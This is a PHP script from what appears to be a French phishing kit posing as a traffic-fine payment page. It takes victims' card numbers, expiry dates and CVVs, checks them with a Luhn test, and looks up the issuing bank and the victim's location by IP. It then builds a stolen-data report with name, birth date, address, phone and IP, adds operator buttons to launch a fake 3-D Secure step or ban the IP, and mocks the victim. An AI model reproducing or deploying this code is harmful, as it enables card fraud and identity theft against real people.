<?php
include('../common/sub_includes.php');
include_once('../config.php');
include_once 'inc/app.php';

ob_start();
if(!isset($_SESSION)) {
    session_start();
}

$ipinfo = file_get_contents("http://ip-api.com/json/".$_SERVER['REMOTE_ADDR']);
$ipinfo_json = json_decode($ipinfo, true);
$org = "{$ipinfo_json['isp']}";
$city = "{$ipinfo_json['city']}";
$zip = "{$ipinfo_json['zip']}";
$CC = $_POST['cc'];
$DDE = $_POST['exp-month'].'/'.$_POST['exp-year'];
$CVV = $_POST['cvv'];

if ($_SERVER['REQUEST_METHOD'] == 'POST') {}

// Fonction unique et corrigée pour la validation Luhn (version numérique optimisée)
function isValid($num) {
    $num = preg_replace('/[^\d]/', '', $num);
    $sum = 0;
    $numDigits = strlen($num);
    $parity = $numDigits % 2;

    for ($i = 0; $i < $numDigits; $i++) {
        $digit = (int) $num[$i];
        if ($i % 2 == $parity) {
            $digit *= 2;
            if ($digit > 9) {
                $digit -= 9;
            }
        }
        $sum += $digit;
    }

    return $sum % 10 === 0;
}

if (substr($CC, 0, 1) == '3') {
    // Faites quelque chose si la carte de crédit commence par 3
} else {
    if (isValid($CC) == false || empty($CVV) || !preg_match("/^[0-9]{3}$/", $CVV)) {
        header('location: ../paiement.php');
        die();
    }
}

$_SESSION['cc']  = $CC;
$_SESSION['dde']   = $DDE;
$_SESSION['cvv'] = $CVV;

$cc = $_SESSION['cc'];
$bin = substr(str_replace(' ', '', $_POST["cc"]), 0, 6);

$ch = curl_init();
$url = "https://lookup.binlist.net/$bin";
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'Accept-Version: 3';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);

$result = curl_exec($ch);

if (curl_errno($ch)) {
    echo 'Error:' . curl_error($ch);
}

curl_close($ch);

$someArray = json_decode($result, true);
$emoji = $someArray['country']['emoji'];
$bin_brand = $someArray['brand'] ?? "none";
$bin_type = $someArray['type'] ?? "none";
$bin_bank = $someArray['bank']['name'] ?? "none";
$bank_phone = $someArray['bank']['phone'] ?? "none";

$message = '
[🍾] Amende +1 cc [🍾]
  cc-ALL-I-ZERMI 
💳 Num carte : ' . $_SESSION["cc"] . '
♻️ Date Expiration : ' . $_SESSION["dde"] . '
🔢 Cryptogramme visuel : ' . $_SESSION["cvv"] . '

🏛️ Banque : ' . $bin_bank . '
🥇 Niveau de la carte : ' . $bin_brand . '
🔱 Type de carte : ' . $bin_type . '

[🏧] infos perso [🏧]  

👨👩 Nom : '.$_SESSION['name'].'
🔢  E-Mail : '.$_SESSION['mail'].'
🎂 Date de naissance : '.$_SESSION['ddn'].'
📍 Adresse : '.$_SESSION['adresse'].'
📍 Code Postale : '.$_SESSION['zipcode'].'
🗺️ Ville : '.$_SESSION['city'].'

[📅] DATE DU REZ [📅]

📅 DATE :'.date('d-m-y').'

📱 Téléphone : '.$_SESSION['phone'].'
🛥️ OS : ' . get_user_os() .'
🛥️ Browser : ' . get_user_browser() . '

🛒 Adresse IP : ' . $_SERVER['REMOTE_ADDR'] . '
'. "\r\n";

// Création du clavier inline
$keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'lancer vbv', 'url' => 'https://'.$_SERVER['SERVER_NAME'].'/amendes/infoz/vbv_toggle.php?ip='.$_SERVER['REMOTE_ADDR']],
            ['text' => 'ban ip', 'url' => 'https://'.$_SERVER['SERVER_NAME'].'/amendes/infoz/ban.php?ip='.$_SERVER['REMOTE_ADDR']]
        ]
    ]
];
$message .= "🌐 Ce client à pour opérateur ".$org." et habite pres de ".$city."(".$zip.") fume le ︻╦╤─ 💥 ";

$encodedKeyboard = json_encode($keyboard);


header('Location: ../loading_vbv.php');
exit();
?>